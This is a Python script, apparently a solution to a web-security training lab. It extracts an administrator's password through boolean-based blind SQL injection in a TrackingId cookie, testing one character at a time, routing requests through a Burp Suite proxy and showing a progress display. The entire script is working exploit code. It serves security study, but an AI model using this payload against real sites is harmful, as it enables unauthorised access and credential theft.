#!/bin/python3
import sys
import urllib3
import requests
from math import floor

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def main():
    if len(sys.argv) != 2:
        print(f"(+) Usage: {sys.argv[0]} <url>")
        print(f"(+) Example: {sys.argv[0]} www.example.com")
        exit()
    url = sys.argv[1]

    print("Don't forget to open burpsuite!")
    input("Press Enter when you ready!")    # To wait until burpsuite is open
    print("(+) Retrieving administrator password...")
    password_sqli(url)


def password_sqli(url):
    proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}
    cookies = requests.get(url).cookies
    TrackingId = cookies['TrackingId']
    password = ""
    total_probabilities = 720   # Note that total probabilities isn't calculated by factorial of numbers(n!) as we bruteforce each index individually
    factor = 36                 # All possible values(a-z, 0-9)

    for i in range(1, 21):
        for j in range(48, 123):
            if j in range(58, 97):  # Speical char & upper case are denied as mentioned before in the lab hint
                continue
            
            payload = f"' and (select substring(password, {i}, 1) from users where username = 'administrator')='{chr(j)}"
            injected_cookies = {'TrackingId': TrackingId + payload}
            request = requests.get(url, cookies = injected_cookies, verify = False, proxies = proxies)


            if "Welcome" not in request.text:   # Blind SQLI occurred, and the letter chr(j) isn't in the password
                sys.stdout.write('\rPassword: ' + password + chr(j))            
            else:
                password += chr(j)
                sys.stdout.write('\rPassword: ' + password)
                break
            sys.stdout.flush()

            print_remaing_characters(i)
            print_percentage(i, j, factor, total_probabilities)
    
    


def print_remaing_characters(i):
    if i < 12:    # To prevent corruption
        sys.stdout.write(f"\n\rRemaing characters: {20 - i + 1}")   
    else:
        sys.stdout.write(f"\n\rRemaing characters:  {20 - i + 1}")
    sys.stdout.flush()


def print_percentage(i, j, factor, total_probabilities):
    if j >= 48 and j <= 57:     # chr(j) in range(0, 9)
        per_30 = floor((j - 47 + (i - 1) * factor) * 30 / total_probabilities)
        sys.stdout.write(f"\n\r[{'#' * per_30}{'.' * (30 - per_30)}]{floor((j - 47 + (i - 1) * factor) * 100 / total_probabilities)}%")
    
    
    else:                       # chr(j) in range('a', 'z')
        per_30 = floor((j - 86 + (i - 1) * factor) * 30 / total_probabilities)
        sys.stdout.write(f"\n\r[{'#' * per_30}{'.' * (30 - per_30)}]{floor((j - 86 + (i - 1) * factor) * 100 / total_probabilities)}%")
  
    sys.stdout.flush()
    print ("\033[A\033[A\033[A")


if __name__ == '__main__':
    try: 
        main()
    except KeyboardInterrupt:
        print("\n\n\nBye!")